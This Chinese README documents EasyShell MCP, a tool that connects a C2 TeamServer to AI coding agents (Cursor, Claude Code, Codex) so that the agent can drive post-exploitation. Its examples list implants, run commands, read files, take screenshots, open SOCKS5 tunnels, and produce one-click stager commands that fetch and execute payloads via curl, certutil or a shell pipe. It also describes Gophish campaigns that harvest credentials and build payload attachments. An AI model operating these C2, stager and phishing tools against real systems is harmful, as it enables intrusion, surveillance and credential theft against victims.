# EasyShell MCP — 最简单使用指南

把 EasyShell TeamServer 接入 Cursor / Claude Code / Codex，在对话里直接控制上线植入体。

> **使用边界（先读）**：EasyShell / WebShell MCP 是**后渗透 C2 管理通道**，不是 ssh / nc / telnet / curl / 浏览器 / 端口扫描器，也不是“测试目标能否连上”的连接器。
> 只有已取得真实控制权（命令执行 / 主机权限 / 应用或数据库权限，或已连接成功的真实 WebShell）且确需后渗透时才调用；开局侦察、Web/API 请求、PWN 远端交互、常规连接先用原生工具（http_send / curl / exec / pwntools 等）。
> 会话类工具必须使用 `easyshell_list_clients` 返回的真实在线 UID / `webshell_connect` 返回的 `session_id`；不编造 UID、不反复上线/建监听；经典单点题拿到 Flag 或判题成功即停止后渗透动作。

---

## 前置条件

| 项目 | 说明 |
|------|------|
| TeamServer | 已启动，浏览器能打开 `http://你的IP:8080` |
| 账号 | 默认 `admin`，密码首次运行时在控制台或 `logs/` 中查看 |
| Python | 3.10+，已安装 `pip` |
| 客户端 | Cursor / Claude Code / Codex CLI 等支持 MCP 的工具 |

验证服务可达（无需登录）：

```
GET http://127.0.0.1:8080/prod-api/api/crypto/public-key
```

---

## 三步安装（全平台）

```powershell
# 1. 安装依赖
cd easyshell-package\easyshell-mcp
pip install -r requirements.txt

# 2. 一键登录 + 写入全部 MCP 配置 + 安装 Skills
python easyshell_config.py --reinstall

# 3. 重启你的 IDE/CLI
```

`--reinstall` 会自动写入：

| 平台 | 配置文件 |
|------|----------|
| **Cursor** | `~/.cursor/mcp.json` + 项目 `.cursor/mcp.json` |
| **Claude Code** | `~/.claude.json` 项目级 `mcpServers` |
| **Claude Code** | `~/.claude/settings.json`、`~/.claude/mcp.json` |
| **Codex** | `~/.codex/config.toml` + 项目 `.codex/config.toml` |
| **Skills** | `.cursor/skills/` + 项目 `AGENTS.md` |

只装部分平台：

```powershell
python easyshell_config.py --url http://127.0.0.1:8080 --password <密码> --target cursor,claude,codex
```

TeamServer 暂时连不上也能装（复用上次 Token）：

```powershell
python easyshell_config.py --target all --from-config
```

仅同步 Skills：`python easyshell_config.py --install-skills`

卸载全部：`python easyshell_config.py --uninstall`

---

## 各平台验证

| 平台 | 验证方式 |
|------|----------|
| Cursor | 设置 → MCP → `easyshell` 绿色 |
| Claude Code | 重启后输入 `/mcp`，应有 `easyshell_*` 工具 |
| Codex | 重启 CLI，输入 `/mcp` 或问模型能否调用 easyshell 工具 |

排障一句话版：**`/mcp` 里能看到 `easyshell_*` ＝装好了**；一个都看不见就重跑
`python easyshell_config.py --target all --from-config`（复用已保存 Token，不需要重新登录）。

---

## 开始使用

安装完成后，在对话里直接用自然语言，例如：

```
帮我诊断 EasyShell 连接
列出所有在线植入体
对 uid=xxx 执行 whoami 和 ipconfig，合并成一条命令
```

Agent 会自动调用 `easyshell_*` MCP 工具（Cursor / Claude Code / Codex 通用，WebShell 是 `webshell_*`，同一个 server）。

---

## 新目标上线：一键上线命令（15 分钟窗口）

控制台的「一键上线」命令现在 MCP 也能直接出，不用再点 Web 复制：

```
easyshell_list_listeners()                          # 先看有哪个运行中的监听器
easyshell_oneclick_command("0.0.0.0:8080", "windows")   # 出命令（顺手开窗）
easyshell_oneclick_command("0.0.0.0:8080", "linux")
easyshell_listener_stage_unlock("0.0.0.0:8080", 900)    # 只开窗、不出命令
```

- 命令形态与控制台完全一致：Windows 落 `%TEMP%\<随机名>.bat`（`curl.exe`，失败回退
  `certutil`），Linux `|sh`，macOS `bash -c`；路径取系统设置 `one_click_stage_path`（默认 `/file`）。
- **窗口默认 900 秒（15 分钟），上限 3600**；只存在内存里，TeamServer 重启即失效。
  过期后目标拉脚本会 **404**，所以要**每次重新获取**（`easyshell_oneclick_command` 会重新开窗）。
- 系统设置开了「监听器一键上线（永久）」(`one_click_stage_enabled`) 就不需要窗口，工具会自动跳过开窗。
- KCP/UDP、DNS、OSS 没有 curl/certutil 能拉的 HTTP 端点，不支持一键命令，用 `easyshell_gen_payload`。

## Web 投递：没开窗口下载就是 404

投递端口的下载默认是关的（服务端 `gatedWebDeliveryBytesHandler` → `http.NotFound`）：
系统设置 `webdelivery_anonymous_enabled` 关着、又没有该端口的临时窗口时，`GET /<文件名>` 直接 404。

```
easyshell_start_webdelivery("websocket://c2:443", "windows", "amd64", "8088")
#   → 默认顺手 temp-unlock 900 秒，返回下载 URL + 到期时间
easyshell_webdelivery_control("temp-unlock", "8088", 1800)   # 过期后重新放行（可指定时长）
easyshell_webdelivery_control("temp-revoke", "8088")         # 提前收回
```

---

## 五个最常用操作

```
① easyshell_diagnose()
② easyshell_list_clients()
③ easyshell_exec_cmd(uid, 'cmd /c "whoami&ipconfig"')
④ easyshell_read_file(uid, "C:/result.txt")
⑤ easyshell_start_socks5(uid, port=1080, force=True)
```

---

## 三条避坑法则

1. **命令合并一条发** — 不要连发多条 `exec_cmd`
2. **读文件走 API** — `easyshell_read_file`，不要用 `type`
3. **隧道出口是植入体** — 本机能直连内网时优先 `easyshell_send_http`

---

## 截屏与对话展示

单次截屏走同步 REST（实时键鼠/录屏仍是 Web WebSocket 流），截图会保存为**本机图片**，
在对话里直接打开即可看到并让模型分析画面：

```
easyshell_screen_capture(uid)           # ① 截屏：图片落 easyshell_screenshots/ + 归档服务端历史
                                        # ② 用图像查看能力打开返回的本地路径 → 截图出现在对话中
easyshell_screen_history(uid)           # ③ 换会话后回看：列出归档
easyshell_screen_history_get(id)        #    下载归档图到本机
easyshell_screen_history_delete(id)     #    清理归档
```

- 默认保存目录：MCP 工作目录下 `easyshell_screenshots/`，可用环境变量 `EASYSHELL_SCREENSHOT_DIR` 修改
- 慢 Beacon（http/dns、sleep 大）先 `easyshell_set_sleep(uid, 3)` 再截，必要时加大 `timeout`（上限 300s）
- 无桌面会话的 Windows 宿主会截屏失败（Shell 中 `!Error` 有原因），非工具问题

---

## 加载 Skills

`--reinstall` 已自动同步到 `.cursor/skills/`。也可手动 `@` 引用：

| Skill | 包内权威源（一份，`--install-skills` 直接从这装） |
|-------|------|
| easyshell-c2 | `skill/easyshell-c2.md` |
| easyshell-mcp | `skill/easyshell-mcp.md` |
| easyshell-real | `skill/easyshell-real.md` |
| easyshell-lateral | `skill/easyshell-lateral.md` |
| easyshell-phishing | `skill/easyshell-phishing.md` |
| easyshell-payload | `skill/easyshell-payload.md` |
| easyshell-pentest | `skill/easyshell-pentest.md` |

> 以前在 `easyshell-mcp/<name>/skill.md` 还留过一套同名副本，两边各改一次必然漂移，已删除；
> 现在只有 `skill/` 一份。

Codex / Claude 也会读取项目根目录 `AGENTS.md` 中的技能索引；
Cursor 的 skill 是 `.cursor/skills/<名>/SKILL.md`（frontmatter 含 `name` + `description`，本仓库已就绪）。

---

## 目录结构

```
easyshell-package/
├── README.md
├── easyshell-mcp/
│   ├── server.py                # 工具注册 + easyshell_* 实现
│   ├── easyshell_api.py         # TeamServer API 客户端（AES-GCM + RSA-OAEP）
│   ├── easyshell_config.py      # 多平台一键配置（Cursor / Claude / Codex + skills 安装）
│   ├── webshell_api.py          # WebShell（原 MoreLian）RPC 客户端
│   ├── webshell_tools.py        # webshell_* 21 个工具
│   ├── mcp_compat.py            # mcp 1.x/2.x 入口兼容
│   ├── pentest_common.py        # 脚本公共 API（TARGET_HOME/target_path 等）
│   ├── requirements.txt
│   ├── config.example           # 真实 config 由 --reinstall 生成（含 token，已被 .gitignore 排除）
│   └── tests/                   # 离线回归（gophish / 一键上线 / webshell 工具）
├── skill/                       # 技能权威源：easyshell-{c2,mcp,real,lateral,phishing,payload,pentest}.md
├── memory/                      # 经验沉淀（运维 / 隧道）
└── (运行时生成) easyshell_screenshots/   # MCP 截屏落盘；可用 EASYSHELL_SCREENSHOT_DIR 指定
```

发布到下游（例如 CyberStrikeAI 的 `plugins/easyshell-package/`）时只带
`easyshell-mcp/` 的 10 个运行时文件 + `skill/` + `memory/` + README，
**不带** `config`（含 token）、`tests/`、`__pycache__`、截屏产物。

---

## 自写脚本

历史一次性渗透脚本已从包内移除（避免把实战目标与凭据带进仓库）。写新脚本时：

```python
from pentest_common import exec_cmd, read_file, target_path, TARGET_HOME

exec_cmd(uid, 'cmd /c "whoami & ipconfig"')
read_file(uid, target_path("Desktop", "note.txt"))   # 默认 C:/Users/Administrator，可被
                                                     # EASYSHELL_TARGET_HOME 覆盖
```

凭据从 `config` 或环境变量读，日常操作优先用 MCP 工具。

---

## API 要点

| 项目 | EasyShell |
|------|-----------|
| 植入体 ID | 字符串 `uid` |
| API 前缀 | `/prod-api/api` |
| 认证 | `Authorization2: Bearer JWT` |
| 载荷 | AES-GCM + RSA（MCP 已封装） |
| 读文件 | 完整路径 `path` |

---

## 邮件钓鱼（Gophish）

两套入口，同一套内嵌 Gophish 与数据库：

**① Web 顶栏「邮件钓鱼」**（需系统设置 `gophish_enabled=true`）

```
1. 配置 SMTP 发送配置 → 发送测试邮件
2. 导入用户组 CSV
3. 创建模板（可一键生成 EasyShell 载荷附件）
4. 创建活动 → 查看打开/点击/提交凭据
5. 植入体上线后 → @easyshell-real 做后渗透
```

**② MCP 全流程（14 个工具，不点 Web 也能打完）**

| 工具 | 用途 |
|------|------|
| `gophish_status` / `gophish_dashboard` | 模块 enabled/ready、总量统计 |
| `gophish_list` / `create` / `update` / `delete` / `batch_delete` | SMTP、用户组、模板、落地页、活动 CRUD |
| `gophish_campaign_results` / `campaign_control` | 结果与捕获凭据、归档、重投失败 |
| `gophish_send_test_email` | 取 SMTP（含解密密码）+ 模板发测试信 |
| `gophish_import_group` / `import_site` / `import_email` | CSV 建组、克隆站点、EML 转模板 |
| `gophish_build_attachment` | 生成载荷 ZIP 附件 |

```
gophish_status → create("smtp",…) → send_test_email(1,"me@x.com")
→ import_group(csv,"财务部") → create("templates",…) → create("pages",…)
→ create("campaigns", {"template":{"name":…},"smtp":{"name":…},"groups":[{"name":…}],"url":…})
→ campaign_results(1) → campaign_control("complete",1)
```

- 工具内部走 `/prod-api/api/gophish/api/*` 白名单代理，**明文 JSON**（`gophish/` 前缀跳过 AES 封装），只靠 JWT
- 集合接口带尾斜杠（`/api/smtp/`），单对象 `/api/smtp/{id}`；`campaign` 用 **name** 引用 template/page/smtp/groups
- 离线回归（假 TeamServer，不需要真服务）：`python easyshell-mcp\tests\test_gophish_tools_offline.py`

详细 SOP：`skill/easyshell-phishing.md`

---

## 更多文档

- TeamServer：`easyshell_server/docs/USAGE.md`
- 内网横向：`skill/easyshell-lateral.md`
- 隧道方法论：`memory/easyshell-tunnel-lessons.md`
- 实战复盘：`memory/easyshell-ops-lessons.md`
